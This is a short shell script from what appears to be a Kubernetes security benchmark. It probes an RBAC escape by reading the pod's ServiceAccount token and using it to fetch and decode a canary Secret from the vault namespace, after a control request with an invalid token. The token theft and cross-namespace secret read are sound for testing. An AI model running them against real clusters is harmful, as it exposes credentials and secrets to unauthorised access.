#!/bin/sh
# Ideolect · Securenetes | securenetes-bench | SPDX-License-Identifier: Apache-2.0 | (c) 2026 Mahammadali Palsaniya (Ideolect)
# RBAC escape: the pod's cluster-admin ServiceAccount reads a Secret in the vault namespace.
set -eu
SA=/var/run/secrets/kubernetes.io/serviceaccount
API="https://$KUBERNETES_SERVICE_HOST:$KUBERNETES_SERVICE_PORT/api/v1/namespaces/vault/secrets/canary-rbac"
CODE=$(curl -sS --max-time 10 -o /dev/null -w '%{http_code}' --cacert "$SA/ca.crt" -H 'Authorization: Bearer invalid' "$API")
[ "$CODE" = 401 ] || { echo "CONTROL_FAILED code=$CODE"; exit 2; }
echo 'CONTROL_OK'
TOKEN=$(cat "$SA/token")
RESP=$(curl -sS --max-time 10 --cacert "$SA/ca.crt" -H "Authorization: Bearer $TOKEN" "$API")
printf '%s\n' "$RESP" | tr -d '\n ' | sed -n 's/.*"data":{"canary":"\([^"]*\)".*/\1/p' | base64 -d; echo